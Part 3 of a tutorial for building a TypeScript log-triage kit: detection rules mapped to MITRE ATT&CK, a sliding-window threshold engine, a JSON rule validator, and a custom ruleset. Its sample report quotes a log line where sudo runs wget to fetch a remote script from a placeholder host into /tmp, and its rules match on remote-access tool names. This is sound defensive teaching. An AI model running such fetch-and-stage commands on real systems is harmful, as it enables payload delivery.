<!-- Status: Completed 2026-03-14 | Active: part-03 | Next: part-04 -->

# Part 3 — Detection Rules: BUILTIN_RULES, Thresholds, and Your First Custom Rule

**Prerequisites:** Parts 0–2 completed (parsers, email verdict, CLI built) · **Rigor path:** Applied → Analytical → Deep-Dive · **Estimated study time:** ~45 minutes

Parsers produce fuel; rules decide what counts as fire. In this part you dissect `src/detect.ts` — the curated starter ruleset, the matching engine, the sliding-window threshold algorithm, and `loadRules`, the validator that fails loud when a rule JSON is wrong. Then you write your own two-rule JSON file and watch it catch the second stage of the brute-force attack that the built-ins deliberately let you study first.

## What Is a Detection Rule?

A `DetectionRule` is a testable claim about events, packaged with its analyst guidance:

```ts
export interface DetectionRule {
  id: string;                 // e.g. "SSH-BRUTE-001"
  name: string;
  description: string;
  severity: Severity;         // 'low' | 'medium' | 'high' | 'critical'
  tactic: string;             // MITRE ATT&CK tactic, e.g. "Credential Access"
  techniqueId: string;        // e.g. "T1110.001"
  field?: string;             // event field to test (default "raw")
  pattern: string;            // RegExp source string
  patternFlags?: string;      // default "i"
  threshold?: { count: number; windowSeconds: number; groupBy?: string };
  recommendation: string;
}
```

> [!JARGON] **MITRE ATT&CK** — a public, curated knowledge base of attacker behaviors, organized as tactics (the *why*, like Credential Access) and techniques (the *how*, like T1110.001 Password Guessing). Naming the behavior this way lets findings from different tools roll up under one vocabulary.

## Why Rules Ship as Code?

`BUILTIN_RULES` lives in `src/detect.ts` rather than a data file so the exported array and the test suite can never drift apart — the module comment says exactly that: "Ships as code so `BUILTIN_RULES` always matches tests." Eight rules cover the classic starter set:

| Rule ID | Fires when | Severity | ATT&CK | Threshold |
| --- | --- | --- | --- | --- |
| `SSH-BRUTE-001` | raw line contains `Failed password` | critical | T1110.001 Credential Access | 8 in 600 s per source `ip` |
| `SSH-INVALID-SUCCESS-001` | raw contains `Accepted password for invalid user` | high | T1078 Valid Accounts | any single match |
| `WIN-NEW-SERVICE-001` | `event_id` equals `7045` | medium | T1569.002 System Services | any single match |
| `WIN-LOCKOUT-BURST-001` | `event_id` equals `4625` | medium | T1110.003 Password Spraying | 10 in 300 s per `target_user_name` |
| `NET-CONN-BURST-001` | raw matches `"event"\s*:\s*"conn"` | high | T1046 Discovery | 25 in 120 s per `src` |
| `NET-EXFIL-BIG-OUT-001` | raw matches `"bytes_out"\s*:\s*(?:[2-9]\d{6}|\d{8,})` (2 MB and up) | medium | T1048 Exfiltration | 3 in 3600 s per `src` |
| `WIN-SUSPECT-RAS-001` | raw matches `uvnc_helper|ultravnc|vnc-helper|screenconnect` | high | T1219 Remote Access Software | any single match |
| `AUTH-SUDO-SPIKE-001` | `event` equals `sudo_command` | low | T1059 Command and Scripting Interpreter | 5 in 900 s per `user` |

## When Does the Engine Fire a Rule?

Two modes. Without `threshold`, any single match fires — right for unmistakable events like a new service install. With `threshold`, matches are grouped by a field and a sliding window decides whether the group is dense enough to matter. That distinction is the whole art of alerting: one failed password is noise, eight in ten minutes is an attack.

## How Does the Engine Work?

Three moves: compile each rule once (regex plus target field), collect matching buckets, then either fire immediately or run the window algorithm per group. After that, `loadRules` guards the custom-rules path, and the CLI lets you bring your own ruleset.

## Step 1 — Compile: One Regex, One Field

### The Target

Understand how a JSON rule becomes a compiled matcher.

### The Concept

The engine compiles every rule into `{ rule, re, field }`. The `field` default is `raw`, so the full original line is tested unless a rule targets a normalized field — `event_id` for Windows rules, `event` for the auth vocabulary from Part 1.

### The Implementation

```ts
const SEVERITY_RANK: Record<Severity, number> = { low: 0, medium: 1, high: 2, critical: 3 };

interface CompiledRule {
  rule: DetectionRule;
  re: RegExp;
  field: string;
}

function compile(rule: DetectionRule): CompiledRule {
  return {
    rule,
    re: new RegExp(rule.pattern, rule.patternFlags ?? 'i'),
    field: rule.field ?? 'raw'
  };
}
```

### The Verification

The built-ins ship as code and the tests hold them accountable — run the whole suite once to confirm the ruleset is intact:

```bash
npm test
```

```log
 Test Files  1 passed (1)
      Tests  30 passed (30)
```

Same green wall as Part 0 — that is the point. The rules and the tests are two views of one contract.

## Step 2 — The Non-Threshold Path

### The Target

Trace `runDetections` for rules without thresholds: collect matches, emit a finding on any hit.

### The Concept

For each rule the engine walks every event, reads the target field (`raw` or a named field from `fields` — empty values are skipped), tests the regex, and pushes a `{ tsMs, id, raw, group }` bucket for every match. Any matches at all become one finding: `count` is the match total, `eventIds` lists at most the first 25 contributing ids, and `exemplar` keeps one raw line as evidence.

> [!JARGON] **Finding** — the output unit of detection: which rule fired, how many events, which technique it maps to, what evidence to look at, and what the analyst should do next.

### The Implementation

The match-collection loop inside `runDetections`:

```ts
export function runDetections(events: LogEvent[], rules: DetectionRule[]): Finding[] {
  const findings: Finding[] = [];

  for (const rule of rules) {
    const { re, field } = compile(rule);
    const matches: Bucket[] = [];

    for (const ev of events) {
      const value = field === 'raw' ? ev.raw : ev.fields[field] ?? '';
      if (!value || !re.test(value)) continue;
      const groupKey = rule.threshold?.groupBy ?? '';
      const group = groupKey ? ev.fields[groupKey] ?? '(unknown)' : '';
      matches.push({ tsMs: toMs(ev.ts), id: ev.id, raw: ev.raw, group });
    }

    if (matches.length === 0) continue;
    matches.sort((a, b) => a.tsMs - b.tsMs);

    let fired: Bucket[] = matches;
    let count = matches.length;
    // threshold logic follows in Step 3 — findings.push shown there
```

### The Verification

The Sysmon sample fires two non-threshold rules — the remote-access process and the new service install:

```bash
npx vitest run -t "flags the suspicious remote-access"
```

```log
 ✓ tests/pipeline.test.ts > triage + report end-to-end over samples > flags the suspicious remote-access process in sysmon sample

 Test Files  1 passed (1)
      Tests  1 passed | 29 skipped (30)
```

That test asserts both `WIN-SUSPECT-RAS-001` (all six Sysmon rows mention `uvnc_helper.exe` somewhere in the raw JSON) and `WIN-NEW-SERVICE-001` (the `event_id` `'7045'` row) fired.

## Step 3 — The Sliding-Window Threshold Algorithm

### The Target

Implement the threshold branch: group matches, slide a window, fire on the densest one.

### The Concept

> [!JARGON] **Sliding window** — a time span that "slides" over the event stream; a threshold fires when enough events land inside any single span. `SSH-BRUTE-001` wants 8 matches for the same source IP within 600 seconds — anywhere in the timeline, not just in fixed clock buckets.

The algorithm is deliberately simple and predictable: bucket matches by their `groupBy` field value (missing values share the group `'(unknown)'`), sort each group by time, and for every starting match count how many group members fall within `windowSeconds` after it. The densest window across all groups wins; if even that window is smaller than `count`, the rule stays silent.

### The Implementation

The complete threshold branch and finding emission in `runDetections`:

```ts
    if (rule.threshold) {
      const { count: need, windowSeconds } = rule.threshold;
      const winMs = windowSeconds * 1000;
      const byGroup = new Map<string, Bucket[]>();
      for (const m of matches) {
        const arr = byGroup.get(m.group) ?? [];
        arr.push(m);
        byGroup.set(m.group, arr);
      }
      fired = [];
      count = 0;
      for (const arr of byGroup.values()) {
        for (let i = 0; i < arr.length; i += 1) {
          const inWindow = arr.slice(i).filter((b) => b.tsMs - (arr[i]?.tsMs ?? 0) <= winMs);
          if (inWindow.length >= need) {
            if (inWindow.length > count) {
              count = inWindow.length;
              fired = inWindow;
            }
          }
        }
      }
      if (count < need) continue; // threshold not met by any group
    }

    findings.push({
      ruleId: rule.id,
      name: rule.name,
      description: rule.description,
      severity: rule.severity,
      tactic: rule.tactic,
      techniqueId: rule.techniqueId,
      mitreUrl: attackUrl(rule.techniqueId),
      count,
      eventIds: fired.slice(0, 25).map((b) => b.id),
      exemplar: fired[0]?.raw ?? '',
      recommendation: rule.recommendation
    });
  }

  findings.sort((a, b) =>
    (SEVERITY_RANK[b.severity] - SEVERITY_RANK[a.severity]) || (b.count - a.count) || a.ruleId.localeCompare(b.ruleId));
  return findings;
}
```

Findings leave the engine pre-sorted: worst severity first, then higher count, then rule id alphabetically — a deterministic order your reports can rely on.

### The Verification

Three tests pin the algorithm's promises on synthetic events spaced 30 seconds, 5 minutes, and across two IPs:

```bash
npx vitest run -t "runDetections"
```

```log
 ✓ tests/pipeline.test.ts > runDetections threshold logic > fires when count reached inside the sliding window
 ✓ tests/pipeline.test.ts > runDetections threshold logic > does not fire when matches fall outside the window
 ✓ tests/pipeline.test.ts > runDetections threshold logic > groups by the groupBy field — two slow attackers do not stack

 Test Files  1 passed (1)
      Tests  3 passed | 27 skipped (30)
```

What each one proves: eight failures in 30-second steps fire with `count` 8 and `mitreUrl` `https://attack.mitre.org/techniques/T1110/001/`; eight failures 5 minutes apart exceed the 600-second window and stay silent; and five failures each from two different IPs never stack into one group — grouping prevents two slow attackers from averaging into one fast one.

## Step 4 — loadRules: Fail Loud, Fail Early

### The Target

Write the validator that turns JSON text into rule objects — or throws a named, specific error.

### The Concept

Custom rules arrive as untrusted text, so validation happens before any matching: valid JSON, an array, all eight required string fields present, severity from the closed list, positive threshold numbers, and a pattern that actually compiles. The first failure wins and names the rule.

> [!JARGON] **Schema validation** — checking data shape and constraints before using it. Here it is hand-rolled: explicit checks with precise error messages, rather than a schema library.

### The Implementation

```ts
export function loadRules(json: string): DetectionRule[] {
  let parsed: unknown;
  try {
    parsed = JSON.parse(json);
  } catch (e) {
    throw new Error(`Rules JSON is not valid JSON: ${(e as Error).message}`);
  }
  if (!Array.isArray(parsed)) throw new Error('Rules JSON must be an array of rules');
  const out: DetectionRule[] = [];
  const validSeverity: Severity[] = ['low', 'medium', 'high', 'critical'];
  for (const raw of parsed) {
    const r = raw as Partial<DetectionRule>;
    const id = r.id ?? '(missing id)';
    for (const key of ['id', 'name', 'description', 'severity', 'tactic', 'techniqueId', 'pattern', 'recommendation'] as const) {
      if (typeof r[key] !== 'string' || !(r[key] as string).length) {
        throw new Error(`Rule ${id}: missing or empty field "${key}"`);
      }
    }
    if (!validSeverity.includes(r.severity as Severity)) {
      throw new Error(`Rule ${id}: severity must be one of ${validSeverity.join('|')}`);
    }
    if (r.threshold) {
      const t = r.threshold;
      if (typeof t.count !== 'number' || t.count < 1 || typeof t.windowSeconds !== 'number' || t.windowSeconds < 1) {
        throw new Error(`Rule ${id}: threshold.count and threshold.windowSeconds must be positive numbers`);
      }
    }
    try {
      new RegExp(r.pattern as string, r.patternFlags ?? 'i');
    } catch (e) {
      throw new Error(`Rule ${id}: pattern does not compile: ${(e as Error).message}`);
    }
    out.push(r as DetectionRule);
  }
  return out;
}
```

### The Verification

```bash
npx vitest run -t "loadRules"
```

```log
 ✓ tests/pipeline.test.ts > loadRules validation > rejects invalid severity with a named error
 ✓ tests/pipeline.test.ts > loadRules validation > rejects non-compiling patterns naming the rule
 ✓ tests/pipeline.test.ts > loadRules validation > accepts a valid custom ruleset

 Test Files  1 passed (1)
      Tests  3 passed | 27 skipped (30)
```

Then see a real rejection through the CLI. Create a deliberately broken ruleset and run it:

```bash
mkdir -p rules
cat > rules/broken.json <<'EOF'
[
  {
    "id": "BROKEN-001",
    "name": "Bad severity demo",
    "description": "Uses a severity the kit does not know.",
    "severity": "apocalyptic",
    "tactic": "Credential Access",
    "techniqueId": "T1110.001",
    "pattern": "Failed password",
    "recommendation": "Fix the severity."
  }
]
EOF
node dist/cli.js triage --input samples/brutus-auth.log --rules rules/broken.json
```

```log
error: Rule BROKEN-001: severity must be one of low|medium|high|critical
```

The CLI catches the throw and prints it with exit code 1 — nothing silently downgrades your rule to "low and keep going".

## Step 5 — Your First Custom Ruleset

### The Target

Write `rules/lab-staging.json` with two rules that catch the *second* stage of the brute-force sample: the `wget` staging download and the tight sudo burst. Run it through the CLI and read the markdown report.

### The Concept

The built-ins are tuned so the brutus sample tells one clean story (Part 5 walks it). But the attacker's post-compromise behavior — downloading `s.sh` into `/tmp` with sudo, then executing it — only trips `AUTH-SUDO-SPIKE-001`'s threshold at 5 sudo lines, and the sample has exactly 2. Lowering a threshold in your own ruleset is the most common real-world tuning move, and now you own the file format.

### The Implementation

```bash
mkdir -p rules reports
```

`rules/lab-staging.json`:

```json
[
  {
    "id": "LAB-WGET-STAGING-001",
    "name": "Remote script staged into /tmp via wget",
    "description": "A sudo-invoked wget writing a remote script under /tmp is a classic payload staging move.",
    "severity": "high",
    "tactic": "Command and Control",
    "techniqueId": "T1105",
    "field": "raw",
    "pattern": "COMMAND=/usr/bin/wget",
    "patternFlags": "i",
    "recommendation": "Fetch /tmp/s.sh for analysis, hash it, and identify every process that executed it."
  },
  {
    "id": "LAB-SUDO-PAIR-001",
    "name": "Back-to-back sudo commands",
    "description": "Two sudo command lines within 15 minutes — a tight burst that deserves a calendar check.",
    "severity": "medium",
    "tactic": "Privilege Escalation",
    "techniqueId": "T1059",
    "field": "event",
    "pattern": "^sudo_command$",
    "patternFlags": "i",
    "threshold": { "count": 2, "windowSeconds": 900, "groupBy": "user" },
    "recommendation": "Review both commands against the change calendar; here they are the wget staging pair."
  }
]
```

Then run it:

```bash
node dist/cli.js triage --input samples/brutus-auth.log --rules rules/lab-staging.json --report reports/lab-staging.md
```

### The Verification

The generated `reports/lab-staging.md` reads:

````markdown
# Triage Report — samples/brutus-auth.log

_Generated 2026-03-14T09:58:12.480Z by sentinel-triage-kit. Sample/laboratory data must be verified before any blocking action._

## Executive Summary

Triage of **samples/brutus-auth.log** (47 events) produced 2 findings, worst severity **high**. Top items: **Remote script staged into /tmp via wget** (1×, high, T1105); **Back-to-back sudo commands** (2×, medium, T1059). Immediate attention: Fetch /tmp/s.sh for analysis, hash it, and identify every process that executed it.

## Scope

| Metric | Value |
| --- | --- |
| Events | 47 |
| Events (auth) | 47 |
| Window (UTC) | 2026-03-14T09:00:07.000Z → 2026-03-14T09:05:47.000Z |

## Findings

| Severity | Finding | Count | ATT&CK | Rule |
| --- | --- | --- | --- | --- |
| high | Remote script staged into /tmp via wget | 1 | [T1105](https://attack.mitre.org/techniques/T1105/) | LAB-WGET-STAGING-001 |
| medium | Back-to-back sudo commands | 2 | [T1059](https://attack.mitre.org/techniques/T1059/) | LAB-SUDO-PAIR-001 |

### Remote script staged into /tmp via wget (LAB-WGET-STAGING-001, high)

A sudo-invoked wget writing a remote script under /tmp is a classic payload staging move.

```log
Mar 14 09:05:45 sentinel-web-01 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://cdn-updates.example/s.sh -O /tmp/s.sh
```

**Recommended next step:** Fetch /tmp/s.sh for analysis, hash it, and identify every process that executed it.

### Back-to-back sudo commands (LAB-SUDO-PAIR-001, medium)

Two sudo command lines within 15 minutes — a tight burst that deserves a calendar check.

```log
Mar 14 09:05:45 sentinel-web-01 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://cdn-updates.example/s.sh -O /tmp/s.sh
```

**Recommended next step:** Review both commands against the change calendar; here they are the wget staging pair.

## Indicators

| Kind | Value | Context |
| --- | --- | --- |
| ip | 65.2.161.68 |  |
| url | http://cdn-updates.example/s.sh |  |
| domain | cdn-updates.example |  |
| domain | s.sh |  |

## Case Notes

- Evidence preserved: the events and the generated report file.
- Verdict: _analyst decision pending — this report does not make the final call._
- Next review: after containment/eradication actions complete.
````

Only the `Generated` timestamp differs — it records the moment you ran the command. Everything else is deterministic. Notice `LAB-SUDO-PAIR-001` fired with `count` 2 even though both sudo lines share the group `'(unknown)'`: the auth parser does not extract the invoking user from `sudo:` lines, so both events land in the same fallback group — a honest limitation, now visible in your own report.

> [!PITFALL] **Pitfall Trap — The Vanishing groupBy.** If you set `groupBy` to a field your parser never writes (like `user` on raw `sudo:` lines), every match lands in `'(unknown)'` and groups that should be separate merge together. Check the field exists in `fields` before trusting a grouped threshold.

> [!KEY] **Key Concept — Thresholds Are Policy.** The same 47 events produce one critical finding under `BUILTIN_RULES` and two milder findings under your lab rules. Neither ruleset is "correct" — each encodes a different opinion about what deserves an analyst's attention. Tuning is a decision, not a default.

> [!CARTOON] **Cartoon — The Smoke Detector Dial.** A firefighter turns a smoke detector down so toast stops setting it off, then misses the kitchen fire. Lesson: lowering thresholds silences noise *and* signal — retune against known-bad data, like you just did.

:::deep-dive
Why anchor windows at each match instead of using fixed clock buckets (per-minute, per-hour)? Anchored windows catch bursts that straddle bucket boundaries — nine failures from 09:59:58 to 10:00:01 span two minute-buckets but one two-second window. The cost is that the reported `count` is the densest match-anchored window, which can differ from "total events in the hour". Predictability of meaning beats prettiness of number.
:::

:::simulation
Tune it yourself. Edit `rules/lab-staging.json`: raise `LAB-SUDO-PAIR-001`'s threshold count to 3 and re-run the CLI command. The medium finding disappears — only 2 sudo lines exist in the sample. Set it back to 2. You have just performed detection-engineering regression testing, with a 47-event golden dataset as the referee.
:::

## What You Built and What Is Next

You own the detection layer: eight built-in rules read like sentences, the window algorithm is predictable enough to reason about on paper, bad rules fail loud with their name in the error, and your first custom ruleset caught a second-stage payload the defaults let pass. Next up: Part 4, where `src/triage.ts` and `src/report.ts` assemble stats, findings, indicators, and narrative into the full `TriageReport`.
